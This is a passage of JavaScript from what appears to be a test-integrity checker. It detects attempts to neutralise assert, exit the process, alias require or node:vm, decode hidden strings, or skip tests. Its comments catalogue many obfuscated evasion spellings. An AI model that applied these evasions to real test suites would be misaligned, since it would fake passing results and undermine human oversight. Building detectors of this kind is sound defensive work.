    const head = /^\s*(?:\(\s*)*(?:module\s*\.\s*)?/
      .exec(restCode);
    const at = head[0].length;
    if (!/^require\s*\(/.test(restCode.slice(at))) return null;
    const info = requireCallModule(restCode, restSource, at);
    if (!info) return null;
    return { mod: info.mod, after: restCode.slice(info.end) };
  };
  const rhsRequireModule = (restCode, restSource, modules) => {
    const call = rhsRequireCall(restCode, restSource);
    return Boolean(call) && modules.includes(call.mod) &&
      /^\s*(?:\)\s*)*(?:;|,|\)|\]|}|$|\n)/.test(call.after);
  };
  // A bracketed global start: globalThis['process'] /
  // global['Object'] with a literal, composite or
  // template-interpolated key, receiver wrapped or
  // not, followed by `tail` in stripped code. Round-21
  // closed the process/Reflect bracket starts;
  // round-22 متوسط adds Object (the third sibling) and
  // the template key (globalThis[`pro${'cess'}`] kin)
  // to all of them.
  const rhsGlobalBracket = (restCode, restSource,
      target, tail) => {
    const bracket = new RegExp(
      '^\\s*' +
      wrapName('\\b(?:globalThis|global)\\b') +
      '\\s*(?:\\?\\.)?\\s*\\[\\s*(?:\\s|\\+|\\(|\\)|\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\})+\\]' +
      tail).exec(restCode);
    return Boolean(bracket) && literalKeyMatches(
      restSource.slice(0, bracket[0].length), target);
  };
  const rhsIsProcess = (restCode, restSource) =>
    rhsIsAlias(restCode, processAliases) ||
    new RegExp(
      '^\\s*' + wrapName('\\b(?:globalThis|global)\\b') +
      '\\s*(?:\\?\\.\\s*|\\.\\s*)process\\b' +
      '\\s*(?:;|,|\\)|\\]|}|$|\\n)').test(restCode) ||
    rhsRequireModule(restCode, restSource,
      ['node:process', 'process']) ||
    // const p = globalThis['process'] / [`pro${'cess'}`]
    rhsGlobalBracket(restCode, restSource, 'process',
      '\\s*(?:;|,|\\)|\\]|}|$|\\n)');
  const rhsIsAssert = (restCode, restSource) =>
    rhsIsAlias(restCode, assertAliases) ||
    rhsRequireModule(restCode, restSource,
      ['node:assert', 'node:assert/strict', 'assert']);
  const rhsIsObject = (restCode, restSource) =>
    rhsIsAlias(restCode, objectAliases) ||
    new RegExp(
      '^\\s*' + wrapName('\\b(?:globalThis|global)\\b') +
      '\\s*(?:\\?\\.\\s*|\\.\\s*)Object\\b' +
      '\\s*(?:;|,|\\)|\\]|}|$|\\n)').test(restCode) ||
    // Round-22 متوسط: const O = globalThis['Object']
    // (composite/template key included) and
    // const { assign } = globalThis['Object'].
    rhsGlobalBracket(restCode, restSource, 'Object',
      '\\s*(?:;|,|\\)|\\]|}|$|\\n)');
  // const a = Object.assign / O?.defineProperty /
  // (Object).assign / a2 = a (a tracked mutation
  // function): the kind it carries, or null. Round-22
  // متوسط: the wrapped receiver ([Object][0].assign,
  // (0,Object).assign), the bracketed global start
  // (globalThis['Object'].assign) and a wrapped bare
  // function ([assign][0], (0,assign)) extract the
  // same function.
  const rhsObjectFnKind = (restCode, restSource) => {
    const member = new RegExp(
      '^\\s*' + wrapName('\\b(?:' +
        [...objectAliases].map(escName).join('|') +
        ')\\b') +
      '\\s*(?:\\?\\.\\s*|\\.\\s*)' +
      '(defineProperty|defineProperties|assign)\\b' +
      '\\s*(?:\\)\\s*)*(?:;|,|\\)|\\]|}|$|\\n)')
      .exec(restCode);
    if (member) return member[1];
    const globalMember = new RegExp(
      '^\\s*' + wrapName('\\b(?:globalThis|global)\\b') +
      '\\s*(?:\\?\\.)?\\s*\\[\\s*(?:\\s|\\+|\\(|\\)|\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\})+\\]' +
      '\\s*(?:\\)\\s*)*(?:\\?\\.\\s*|\\.\\s*)' +
      '(defineProperty|defineProperties|assign)\\b' +
      '\\s*(?:\\)\\s*)*(?:;|,|\\)|\\]|}|$|\\n)')
      .exec(restCode);
    if (globalMember && literalKeyMatches(
          restSource.slice(0, globalMember[0].length),
          'Object')) {
      return globalMember[1];
    }
    for (const [fnName, kind] of objectFnAliases) {
      if (new RegExp(
            '^\\s*' + wrapName('\\b' + escName(fnName) +
              '\\b') +
            '\\s*(?:;|,|\\)|\\]|}|$|\\n)').test(restCode)) {
        return kind;
      }
    }
    return null;
  };
  // const r = require / (require) / module.require /
  // module['require'] / r2 = r: the require function
  // itself under another name. Round-22 متوسط: the
  // wrapped forms const r = [require][0] /
  // (0,require) / ((require)) bind it the same way.
  const rhsIsRequireFn = (restCode, restSource) => {
    if (rhsIsAlias(restCode,
          new Set(['require', ...requireAliases])) ||
        new RegExp(
          '^\\s*' + wrapName('\\bmodule\\b') +
          '\\s*(?:\\?\\.\\s*|\\.\\s*)require\\b' +
          '\\s*(?:\\)\\s*)*(?:;|,|\\)|\\]|}|$|\\n)')
          .test(restCode)) {
      return true;
    }
    const bracket = new RegExp(
      '^\\s*' + wrapName('\\bmodule\\b') +
      '\\s*(?:\\?\\.)?\\s*\\[\\s*(?:\\s|\\+|\\(|\\)|\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\})+\\]' +
      '\\s*(?:;|,|\\)|\\]|}|$|\\n)').exec(restCode);
    return Boolean(bracket) && literalKeyMatches(
      restSource.slice(0, bracket[0].length), 'require');
  };
  const rhsIsDecoderRoot = (restCode, restSource) => {
    if (/^\s*String\s*\.\s*(?:fromCharCode|fromCodePoint)\s*(?:;|,|\)|$|\n)/
        .test(restCode)) return true;
    // String['fromCharCode'] — key blanked in code.
    return /^\s*String\s*\[\s*(?:\$\{(?:[^{}]|\{[^{}]*\})*\}\s*)?\]\s*(?:;|,|\)|$|\n)/
        .test(restCode) &&
      ['fromCharCode', 'fromCodePoint'].includes(
        literalBodies(restSource.slice(0, 80))[0]);
  };
  const rhsDecoderCall = (restCode) =>
    /^\s*(?:String\s*\.\s*)?(?:fromCharCode|fromCodePoint)\s*\(/
      .test(restCode) ||
    /^\s*Buffer\s*\.\s*from\s*\(/.test(restCode) ||
    [...decoderAliases].some((alias) =>
      new RegExp('^\\s*' + escName(alias) + '\\s*\\(')
        .test(restCode));
  // process.exit/kill/abort extracted into a name:
  // const e = process.exit, const e = p.kill,
  // const e = (process).exit, const e =
  // require('node:process').exit, const e = p['exit'].
  // Round-20 متوسط: the optional member is the same
  // extraction (const e = process?.exit, p?.kill,
  // require('node:process')?.exit) — the old member
  // pattern demanded a second dot after ?. and matched
  // none of them.
  const rhsIsExit = (restCode, restSource) => {
    // Round-22 متوسط: the wrapped receiver extracts
    // the same function — const e = ((process)).exit,
    // const e = (0,process).exit, const e =
    // [process][0].exit, const e = ((p))['exit'] kin.
    for (const alias of processAliases) {
      const esc = escName(alias);
      if (new RegExp('^\\s*' + wrapName('\\b' + esc +
            '\\b') +
            '\\s*(?:\\?\\.\\s*|\\.\\s*)' +
            '(?:exit|kill|abort)\\b').test(restCode)) {
        return true;
      }
      const bracketKey = new RegExp(
        '^\\s*' + wrapName('\\b' + esc + '\\b') +
        '\\s*(?:\\?\\.)?\\s*\\[\\s*(?:\\s|\\+|\\(|\\)|\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\})+\\]')
        .exec(restCode);
      if (bracketKey &&
          ['exit', 'kill', 'abort'].some((word) =>
            literalKeyMatches(restSource.slice(
              0, bracketKey[0].length), word))) {
        return true;
      }
    }
    if (new RegExp(
          '^\\s*' + wrapName('\\b(?:globalThis|global)\\b') +
          '\\s*(?:\\?\\.\\s*|\\.\\s*)process\\b' +
          '\\s*(?:\\?\\.\\s*|\\.\\s*)(?:exit|kill|abort)\\b')
        .test(restCode)) return true;
    // Round-21 متوسط: const e =
    // globalThis['process'].exit / ['exit'] kin.
    // Round-22: template keys join exactly
    // (globalThis[`pro${'cess'}`].exit,
    // globalThis['process'][`ex${'it'}`]).
    const globalBracket = new RegExp(
      '^\\s*' + wrapName('\\b(?:globalThis|global)\\b') +
      '\\s*(?:\\?\\.)?\\s*\\[\\s*(?:\\s|\\+|\\(|\\)|\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\})+\\]' +
      '\\s*(?:(?:\\?\\.\\s*|\\.\\s*)(?:exit|kill|abort)\\b' +
      '|(?:\\?\\.)?\\s*\\[\\s*(?:\\s|\\+|\\(|\\)|\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\})+\\])')
      .exec(restCode);
    if (globalBracket) {
      const joined = literalPartsValue(restSource.slice(
        0, globalBracket[0].length));
      if (joined === 'process' ||
          ['processexit', 'processkill', 'processabort']
            .includes(joined)) {
        return true;
      }
    }
    const call = rhsRequireCall(restCode, restSource);
    return Boolean(call) &&
      ['node:process', 'process'].includes(call.mod) &&
      /^\s*(?:\)\s*)*(?:\?\.|\.)\s*(?:exit|kill|abort)\b/
        .test(call.after);
  };
  // Destructuring bindings, read structurally from
  // stripped code with literal keys/values read back
  // from the source at the same offsets:
  // const { x: k } = { x: 'skip' } binds k to the key,
  // const { exit: e } = process / require('node:process')
  // extracts exit under any name, const { fromCharCode:
  // f } = String aliases the decoder, const { strict: a }
  // = assert aliases assert, and any destructuring out
  // of the vm module or into the name assert is
  // unreviewed. Array form likewise by index
  // (const [k] = ['skip'], const [a] = [assert]).
  const patternEntries = (patternText, patternAt) =>
    splitTopLevel(patternText).map((entry) => {
      const colon = entry.text.indexOf(':');
      const keyText = (colon === -1 ? entry.text
        : entry.text.slice(0, colon)).trim();
      const targetText = (colon === -1 ? entry.text
        : entry.text.slice(colon + 1)).trim();
      let key = /^[A-Za-z_$][\w$]*$/.test(keyText)
        ? keyText : null;
      if (key === null && keyText === '') {
        key = literalBodies(source.slice(
          patternAt + entry.at,
          patternAt + entry.at + entry.text.length))[0] ||
          null;
      }
      const rest = /^\.\.\.\s*([A-Za-z_$][\w$]*)$/
        .exec(targetText);
      const target = rest ? rest[1]
        : (/^([A-Za-z_$][\w$]*)\s*(?:=|$)/.exec(targetText) ||
           [])[1] || null;
      return { key, target, isRest: Boolean(rest) };
    });
  // Round-17 متوسط CI 2: literal containers holding
  // assert/process — const o = { a: assert }; o.a.ok =
  // …, const arr = [process]; arr[0].exit(0), nested,
  // shorthand, spread-of-literal, getter-return and
  // member-planted (o.a = assert) forms, plus extraction
  // back out (const a = o.a, const { a } = o). Paths are
  // segment arrays; a container's mere existence flags
  // nothing, only neutralizing/exiting through a path.
  const containerPaths = new Map(); // name -> Map key->{family,segments}
  const addContainerPath = (name, segments, family) => {
    let paths = containerPaths.get(name);
    if (!paths) {
      paths = new Map();
      containerPaths.set(name, paths);
    }
    const key = JSON.stringify(segments);
    if (paths.has(key)) return false;
    paths.set(key, { family, segments });
    return true;
  };
  // Canonical member path at the head of a value
  // (o.a, arr[0], o['a'], (o.a.b)) with a terminator
  // after it, or null. Round-22 متوسط: a wrapped root
  // (((o)).a, [o][0].a, (0,o).a) is the same path.
  const canonicalMemberPath = (text, sourceText) => {
    const head = new RegExp(
      '^\\s*' + wrapName('([A-Za-z_$][\\w$]*)'))
      .exec(text);
    if (!head) return null;
    // The root name is whichever wrap alternative
    // captured it.
    const root = head.slice(1).find((g) => g !== undefined);
    if (!root) return null;
    const literals = literalBodies(sourceText.slice(0, 160));
    let rest = text.slice(head[0].length);
    const segments = [];
    for (;;) {
      // Round-21 متوسط: an optional segment is the same
      // path (const p = o?.p, arr?.[0]).
      const tok = /^\s*(?:(?:\?\.\s*|\.\s*)([A-Za-z_$][\w$]*)|(?:\?\.)?\s*\[\s*(\d+)\s*\]|(?:\?\.)?\s*\[\s*(?:\$\{(?:[^{}]|\{[^{}]*\})*\}\s*)?\])/
        .exec(rest);
      if (!tok) break;
      if (tok[1] !== undefined) segments.push(tok[1]);
      else if (tok[2] !== undefined) segments.push(Number(tok[2]));
      else {
        const key = literals.shift();
        if (key === undefined) return null;
        segments.push(key);
      }
      rest = rest.slice(tok[0].length);
    }
    if (segments.length === 0 ||
        !/^\s*(?:\)\s*)*(?:;|,|\)|\]|}|$|\n)/.test(rest)) {
      return null;
    }
    return { root, segments };
  };
  const familyOfValue = (valueCode, valueSource) => {
    if (rhsIsAssert(valueCode, valueSource)) return 'assert';
    if (rhsIsProcess(valueCode, valueSource)) return 'process';
    const member = canonicalMemberPath(valueCode, valueSource);
    if (member) {
      const paths = containerPaths.get(member.root);
      const found = paths &&
        paths.get(JSON.stringify(member.segments));
      if (found) return found.family;
    }
    return null;
  };
  // Paths inside the object/array literal at offset `at`
  // in stripped code, collected into out (key -> entry).
  const parseLiteralPaths = (at, base, out, indexOffset) => {
    const open = code[at];
    const close = balancedEnd(code, at);
    const entries = splitTopLevel(code.slice(at + 1, close));
    const collect = (segments, family) => {
      if (family) {
        out.set(JSON.stringify(segments),
          { family, segments });
      }
    };
    entries.forEach((part, idx) => {
      const partAt = at + 1 + part.at;
      const lead = part.text.length -
        part.text.trimStart().length;
      const textAt = partAt + lead;
      const spread = /^\.\.\.\s*/.exec(part.text.trimStart());
      if (spread) {
        const valueAt = textAt + spread[0].length;
        if (code[valueAt] === '{' || code[valueAt] === '[') {
          parseLiteralPaths(valueAt, base, out,
            open === '[' ? (indexOffset || 0) + idx : 0);
        } else if (open === '{') {
          const name = (/^([A-Za-z_$][\w$]*)/.exec(
            code.slice(valueAt, valueAt + 60)) || [])[1];
          const paths = name && containerPaths.get(name);
          if (paths) {
            for (const entry of paths.values()) {
              collect([...base, ...entry.segments],
                entry.family);
            }
          }
        }
        return;
      }
      if (open === '[') {
        const segments = [...base, (indexOffset || 0) + idx];
        if (code[textAt] === '{' || code[textAt] === '[') {
          parseLiteralPaths(textAt, segments, out, 0);
        } else {
          collect(segments, familyOfValue(
            code.slice(textAt, textAt + 120),
            source.slice(textAt, textAt + 200)));
        }
        return;
      }
      const getter = /^get\s+(?:([A-Za-z_$][\w$]*)|\[\s*(?:\$\{(?:[^{}]|\{[^{}]*\})*\}\s*)?\])\s*\(\s*\)\s*\{\s*return\s+/
        .exec(part.text.trimStart());
      if (getter) {
        const key = getter[1] !== undefined ? getter[1]
          : literalBodies(source.slice(
              textAt, textAt + getter[0].length))[0];
        const returnAt = textAt + getter[0].length;
        if (key !== undefined) {
          collect([...base, key], familyOfValue(
            code.slice(returnAt, returnAt + 120),
            source.slice(returnAt, returnAt + 200)));
        }
        return;
      }
      const colon = part.text.indexOf(':');
      if (colon === -1) {
        // Shorthand { assert } / { process } / { a }.
        const name = part.text.trim();
        if (/^[A-Za-z_$][\w$]*$/.test(name)) {
          collect([...base, name], familyOfValue(
            name + ';', name + ';'));
        }
        return;
      }
      const keyText = part.text.slice(0, colon).trim();
      let key = null;
      if (/^[A-Za-z_$][\w$]*$/.test(keyText)) key = keyText;
      else if (/^\d+$/.test(keyText)) key = Number(keyText);
      else {
        const bodies = literalBodies(
          source.slice(partAt, partAt + colon));
        if (bodies.length > 0) key = bodies.join('');
      }
      if (key === null) return;
      let valueAt = partAt + colon + 1;
      while (valueAt < code.length && /\s/.test(code[valueAt])) {
        valueAt++;
      }
      const segments = [...base, key];
      if (code[valueAt] === '{' || code[valueAt] === '[') {
        parseLiteralPaths(valueAt, segments, out, 0);
      } else {
        collect(segments, familyOfValue(
          code.slice(valueAt, valueAt + 120),
          source.slice(valueAt, valueAt + 200)));
      }
    });
  };
  const scanContainers = () => {
    let grew = false;
    const merge = (name, out) => {
      for (const entry of out.values()) {
        if (addContainerPath(name, entry.segments,
            entry.family)) {
          grew = true;
        }
      }
    };
    const carrierRe = new RegExp('\\b(?:' +
      [...assertAliases, ...processAliases,
        ...containerPaths.keys()].map(escName).join('|') +
      ')\\b');
    for (const m of code.matchAll(
        /\b(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=\s*([{\[])|(?:^|[;{}(),]\s*)([A-Za-z_$][\w$]*)\s*=(?![=>])\s*([{\[])/gm)) {
      const name = m[1] || m[3];
      const at = m.index + m[0].length - 1;
      // A literal naming no assert/process carrier (and
      // no require, for a composite module value) cannot
      // hold one; skip the recursive parse.
      const span = code.slice(at, balancedEnd(code, at) + 1);
      if (!carrierRe.test(span) && !/\brequire\s*\(/.test(span)) {
        continue;
      }
      const out = new Map();
      parseLiteralPaths(at, [], out, 0);
      merge(name, out);
    }
    // Member planting: o.a = assert; arr[0] = process;
    // o['a'] = assert. Round-22 متوسط: a wrapped root
    // (((o)).a = assert, [o][0].a = process) plants
    // the same path.
    for (const m of code.matchAll(new RegExp(
        wrapName('([A-Za-z_$][\\w$]*)') +
        '((?:\\s*\\.\\s*[A-Za-z_$][\\w$]*' +
        '|\\s*\\[\\s*\\d+\\s*\\]|\\s*\\[\\s*(?:\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\}\\s*)?\\])+)\\s*=' +
        '(?![=>])', 'g'))) {
      const root = m.slice(1, -1)
        .find((g) => g !== undefined);
      const member = root && canonicalMemberPath(
        root + m[m.length - 1] + ';',
        source.slice(m.index, m.index + m[0].length) + ';');
      if (!member) continue;
      const rhsAt = m.index + m[0].length;
      const family = familyOfValue(
        code.slice(rhsAt, rhsAt + 120),
        source.slice(rhsAt, rhsAt + 200));
      if (family && addContainerPath(member.root,
          member.segments, family)) {
        grew = true;
      }
    }
    // Container alias: const o2 = o (wrapped root
    // const o2 = ((o)) / [o][0] / (0,o) likewise).
    for (const { varName, restCode } of bindings) {
      const alias = new RegExp(
        '^\\s*' + wrapName('([A-Za-z_$][\\w$]*)') +
        '\\s*(?:;|,|\\)|$|\\n)').exec(restCode);
      const root = alias && alias.slice(1)
        .find((g) => g !== undefined);
      const paths = root && containerPaths.get(root);
      if (paths) merge(varName, paths);
    }
    return grew;
  };
  const scanDestructuring = () => {
    let grew = false;
    const add = (set, value) => {
      if (value && !set.has(value)) {
        set.add(value);
        grew = true;
      }
    };
    for (const m of code.matchAll(
        /\b(?:const|let|var)\s*\{|\(\s*\{/g)) {
      const open = m.index + m[0].length - 1;
      const close = balancedEnd(code, open);
      const entries = patternEntries(
        code.slice(open + 1, close), open + 1);
      for (const entry of entries) {
        if (entry.target === 'assert') {
          pushOnce('destructure-assert',
            'assert bound by destructuring outside the ' +
            'reviewed import');
        }
      }
      const after = code.slice(close + 1, close + 200);
      const eq = /^\s*=\s*/.exec(after);
      if (!eq) continue;
      const rhsAt = close + 1 + eq[0].length;
      const rhsCode = code.slice(rhsAt, rhsAt + 160);
      const rhsSource = source.slice(rhsAt, rhsAt + 240);
      if (rhsCode.startsWith('{')) {
        // Object-literal RHS: map each key to its literal
        // or decoder-built value.
        const rhsClose = balancedEnd(code, rhsAt);
        const values = new Map();
        for (const part of splitTopLevel(
            code.slice(rhsAt + 1, rhsClose))) {
          const colon = part.text.indexOf(':');
          if (colon === -1) {
            // Shorthand { assert } / { process }.
            const name = part.text.trim();
            if (/^[A-Za-z_$][\w$]*$/.test(name)) {
              values.set(name, {
                value: null, valueCode: name + ';',
                valueSource: name + ';'
              });
            }
            continue;
          }
          const keyText = part.text.slice(0, colon).trim();
          let key = /^[A-Za-z_$][\w$]*$/.test(keyText)
            ? keyText : null;
          const valueAt = rhsAt + 1 + part.at + colon + 1;
          if (key === null) {
            const bodies = literalBodies(source.slice(
              rhsAt + 1 + part.at, valueAt));
            if (bodies.length > 0) key = bodies.join('');
          }
          if (key === null) continue;
          const value = leadingLiteralValue(
            source.slice(valueAt, valueAt + 160));
          const valueCode = code.slice(valueAt, valueAt + 80);
          values.set(key, {
            value, valueCode,
            valueSource: source.slice(valueAt, valueAt + 200)
          });
        }
        for (const entry of entries) {
          const found = entry.key !== null &&
            values.get(entry.key);
          if (!found || !entry.target) continue;
          if ((found.value !== null &&
              dangerKeyWords.includes(found.value)) ||
              rhsDecoderCall(found.valueCode) ||
              rhsIsAlias(found.valueCode, skipBound)) {
            add(skipBound, entry.target);
          }
          // Round-17: const { a } = { a: assert } and
          // the process kin alias the target itself.
          const family = familyOfValue(
            found.valueCode, found.valueSource);
          if (family === 'assert') {
            add(assertAliases, entry.target);
          }
          if (family === 'process') {
            add(processAliases, entry.target);
          }
        }
        continue;
      }
      const fromProcess = rhsIsProcess(rhsCode, rhsSource);
      const fromAssert = rhsIsAssert(rhsCode, rhsSource);
      const fromString = rhsIsAlias(rhsCode,
        new Set(['String']));
      const fromVm = rhsIsAlias(rhsCode, new Set(['vm'])) ||
        rhsRequireModule(rhsCode, rhsSource,
          ['node:vm', 'vm']);
      // Round-21 متوسط: const { assign } = Object /
      // { defineProperty: dp } = O carries the mutation
      // function; const { require: r } = module carries
      // require itself (banned at the binding).
      const fromObject = rhsIsObject(rhsCode, rhsSource);
      const fromModule = rhsIsAlias(rhsCode,
        new Set(['module']));
      // Round-17: destructuring out of a named container
      // (const { a } = o where o.a holds assert);
      // round-22: a wrapped root (const { a } = ((o)))
      // destructures the same container.
      const containerMatch = new RegExp(
        '^\\s*' + wrapName('([A-Za-z_$][\\w$]*)') +
        '\\s*(?:;|,|\\)|$|\\n)').exec(rhsCode);
      const containerName = containerMatch &&
        containerMatch.slice(1)
          .find((g) => g !== undefined);
      const fromContainer = containerName &&
        containerPaths.get(containerName);
      for (const entry of entries) {
        if (!entry.target) continue;
        if (entry.isRest) {
          if (fromProcess) add(processAliases, entry.target);
          if (fromAssert) add(assertAliases, entry.target);
          if (fromObject) add(objectAliases, entry.target);
          if (fromContainer) {
            for (const held of fromContainer.values()) {
              if (addContainerPath(entry.target,
                  held.segments, held.family)) {
                grew = true;
              }
            }
          }
          continue;
        }
        if (fromContainer && entry.key !== null) {
          const held = fromContainer.get(
            JSON.stringify([entry.key]));
          if (held && held.family === 'assert') {
            add(assertAliases, entry.target);
          }
          if (held && held.family === 'process') {
            add(processAliases, entry.target);
          }
          // Nested held paths under this key ride along:
          // const { a } = o where o.a.b holds assert
          // makes a.b the assert path.
          for (const nested of fromContainer.values()) {
            if (nested.segments[0] === entry.key &&
                nested.segments.length > 1 &&
                addContainerPath(entry.target,
                  nested.segments.slice(1), nested.family)) {
              grew = true;
            }
          }
        }
        if (fromProcess &&
            ['exit', 'kill', 'abort'].includes(entry.key)) {
          pushOnce('destructure-exit-' + entry.target,
            'process.' + entry.key + ' destructured into ' +
            entry.target);
          add(exitBound, entry.target);
        }
        if (fromAssert && entry.key === 'strict') {
          add(assertAliases, entry.target);
        }
        if (fromString &&
            ['fromCharCode', 'fromCodePoint']
              .includes(entry.key)) {
          add(decoderAliases, entry.target);
        }
        if (fromVm) {
          pushOnce('destructure-vm',
            'node:vm destructured outside the reviewed ' +
            'createContext/runInContext forms');
        }
        if (fromObject &&
            ['assign', 'defineProperty', 'defineProperties']
              .includes(entry.key) &&
            objectFnAliases.get(entry.target) !== entry.key) {
          objectFnAliases.set(entry.target, entry.key);
          grew = true;
        }
        if (fromModule && entry.key === 'require') {
          add(requireAliases, entry.target);
          pushOnce('require-alias-' + entry.target,
            'require destructured out of module into ' +
            entry.target + ' — no reviewed use exists');
        }
      }
    }
    for (const m of code.matchAll(
        /\b(?:const|let|var)\s*\[/g)) {
      const open = m.index + m[0].length - 1;
      const close = balancedEnd(code, open);
      const targets = splitTopLevel(
        code.slice(open + 1, close)).map((entry) =>
        (/^([A-Za-z_$][\w$]*)\s*(?:=|$)/.exec(
          entry.text.trim()) || [])[1] || null);
      for (const target of targets) {
        if (target === 'assert') {
          pushOnce('destructure-assert',
            'assert bound by destructuring outside the ' +
            'reviewed import');
        }
      }
      const after = code.slice(close + 1, close + 40);
      const eq = /^\s*=\s*\[/.exec(after);
      if (!eq) {
        // Round-17: const [a] = arr where arr[0] holds
        // assert/process in a named container.
        const named = new RegExp(
          '^\\s*=\\s*' + wrapName('([A-Za-z_$][\\w$]*)') +
          '\\s*(?:;|,|\\)|$|\\n)')
          .exec(code.slice(close + 1, close + 80));
        const namedRoot = named && named.slice(1)
          .find((g) => g !== undefined);
        const held = namedRoot &&
          containerPaths.get(namedRoot);
        if (held) {
          targets.forEach((target, i) => {
            if (!target) return;
            const entry = held.get(JSON.stringify([i]));
            if (entry && entry.family === 'assert') {
              add(assertAliases, target);
            }
            if (entry && entry.family === 'process') {
              add(processAliases, target);
            }
          });
        }
        continue;
      }
      const rhsAt = close + 1 + eq[0].length - 1;
      const rhsClose = balancedEnd(code, rhsAt);
      const values = splitTopLevel(
        code.slice(rhsAt + 1, rhsClose));
      targets.forEach((target, i) => {
        if (!target || !values[i]) return;
        const valueAt = rhsAt + 1 + values[i].at;
        const value = leadingLiteralValue(
          source.slice(valueAt, valueAt + 160));
        const valueCode = code.slice(valueAt, valueAt + 80);
        if ((value !== null &&
            dangerKeyWords.includes(value)) ||
            rhsDecoderCall(valueCode)) {
          add(skipBound, target);
        }
        if (rhsIsAssert(valueCode,
            source.slice(valueAt, valueAt + 240))) {
          add(assertAliases, target);
        }
        if (rhsIsProcess(valueCode,
            source.slice(valueAt, valueAt + 240))) {
          add(processAliases, target);
        }
      });
    }
    return grew;
  };
  // Round-27 متوسط: a for-of binding over a literal
  // array (for (const a of [assert]) a.ok = …,
  // for (const p of [process]) p.exit(0)) binds the
  // element exactly like const [a] = [assert],
  // which already tracked — the assert/process path
  // lagged the test.skip path (whose member word
  // flags on any receiver) in this form too. The
  // literal-iterator spellings of the same iterable
  // (new Set([assert]), Array.from([assert]),
  // [assert].values()) and an array-destructuring
  // target over literal pairs ride along; a named
  // iterable (for (const a of arr)) and callback
  // extraction ([assert].forEach(a => …)) stay
  // inside the documented dataflow bound.
  const scanForOfBindings = () => {
    let grew = false;
    const addFamily = (target, family) => {
      if (!target || !family) return;
      const set = family === 'assert'
        ? assertAliases : processAliases;
      if (!set.has(target)) {
        set.add(target);
        grew = true;
      }
    };
    for (const m of code.matchAll(
        /\bfor\s*\(\s*(?:(?:const|let|var)\s+)?(\[[^\]]*\]|[A-Za-z_$][\w$]*)\s+of\s+/g)) {
      const iterableAt = m.index + m[0].length;
      const rest = code.slice(iterableAt,
        iterableAt + 240);
      let elements = null;
      const arrayAt = /^(?:\(\s*)?(?:new\s+Set\s*\(\s*|Array\s*\.\s*from\s*\(\s*)?\[/
        .exec(rest);
      if (arrayAt) {
        const open = iterableAt + arrayAt[0].length - 1;
        const close = balancedEnd(code, open);
        elements = splitTopLevel(
          code.slice(open + 1, close))
          .map((part) => ({
            code: code.slice(open + 1 + part.at,
              open + 1 + part.at + 120),
            source: source.slice(open + 1 + part.at,
              open + 1 + part.at + 200)
          }));
      } else {
        const generator =
          /^\(\s*function\s*\*\s*(?:[A-Za-z_$][\w$]*)?\s*\(\s*\)\s*\{([\s\S]*?)\}\s*\)\s*\(\s*\)/
            .exec(rest);
        if (generator) {
          elements = [...generator[1].matchAll(
            /\byield(?![\w$*])\s*([^;]+)/g)]
            .map((yielded) => ({
              code: yielded[1] + ';',
              source: yielded[1] + ';'
            }));
        }
      }
      if (!elements) continue;
      const target = m[1];
      if (target.startsWith('[')) {
        const targets = splitTopLevel(
          target.slice(1, -1)).map((entry) =>
          (/^([A-Za-z_$][\w$]*)\s*(?:=|$)/.exec(
            entry.text.trim()) || [])[1] || null);
        for (const element of elements) {
          const inner = /^\s*\[/.exec(element.code);
          if (!inner) continue;
          const open = element.code.indexOf('[');
          const close = balancedEnd(element.code, open);
          const values = splitTopLevel(
            element.code.slice(open + 1, close));
          targets.forEach((name, i) => {
            if (!name || !values[i]) return;
            const valueAt = open + 1 + values[i].at;
            addFamily(name, familyOfValue(
              element.code.slice(valueAt, valueAt + 120),
              element.source.slice(valueAt,
                valueAt + 200)));
          });
        }
      } else {
        for (const element of elements) {
          addFamily(target, familyOfValue(
            element.code, element.source));
        }
      }
    }
    return grew;
  };
  // Fixpoint: aliases of aliases, in any declaration
  // order, until no set grows.
  for (let round = 0; round < 32; round++) {
    const containersGrew = scanContainers();
    let grew = scanDestructuring() || containersGrew ||
      scanForOfBindings();
    const add = (set, value) => {
      if (!set.has(value)) {
        set.add(value);
        grew = true;
      }
    };
    for (const { varName, restCode, restSource } of bindings) {
      if (rhsIsAssert(restCode, restSource)) {
        add(assertAliases, varName);
      }
      if (rhsIsProcess(restCode, restSource)) {
        add(processAliases, varName);
      }
      // Round-17: extraction out of a container
      // (const a = o.a, const p = arr[0]).
      const heldFamily = familyOfValue(restCode, restSource);
      if (heldFamily === 'assert') add(assertAliases, varName);
      if (heldFamily === 'process') {
        add(processAliases, varName);
      }
      if (rhsIsDecoderRoot(restCode, restSource)) {
        add(decoderAliases, varName);
      }
      if (rhsIsAlias(restCode, decoderAliases)) {
        add(decoderAliases, varName);
      }
      if (rhsDecoderCall(restCode) ||
          rhsIsAlias(restCode, skipBound)) {
        add(skipBound, varName);
      }
      if (rhsIsAlias(restCode, jsonBound)) {
        add(jsonBound, varName);
      }
      if (rhsIsExit(restCode, restSource)) {
        add(exitBound, varName);
      }
      if (rhsIsAlias(restCode, new Set(['vm']))) {
        pushOnce('vm-alias-' + varName,
          'node:vm aliased into ' + varName +
          ' outside the reviewed forms');
      }
      // Round-21 متوسط: Object / its mutation functions
      // / require under another name.
      if (rhsIsObject(restCode, restSource)) {
        add(objectAliases, varName);
      }
      const objectFnKind =
        rhsObjectFnKind(restCode, restSource);
      if (objectFnKind &&
          objectFnAliases.get(varName) !== objectFnKind) {
        objectFnAliases.set(varName, objectFnKind);
        grew = true;
      }
      if (rhsIsRequireFn(restCode, restSource)) {
        add(requireAliases, varName);
        pushOnce('require-alias-' + varName,
          'require aliased into ' + varName +
          ' — no reviewed use exists');
      }
    }
    if (!grew) break;
  }
  // Round-27 متوسط: test options built by a literal
  // container — test('a', Object.fromEntries(
  // [['skip', true]]), …) and its binding
  // (const o = Object.fromEntries([['skip', true]]);
  // test('a', o, …)) — skipped the test while
  // {skip: true}, {...{skip: true}} and
  // Object.assign({},{skip:true}) in the same
  // position already flagged on the key spelling.
  // Judged in the options position only: a
  // fromEntries carrying a skip key elsewhere
  // (a deepEqual fixture) and a timeout option in
  // the same spelling stay green.

  // Round-30 متوسط: test options carried by a
  // class instance — test('x', new (class
  // { skip = true; }), …) skipped the test while
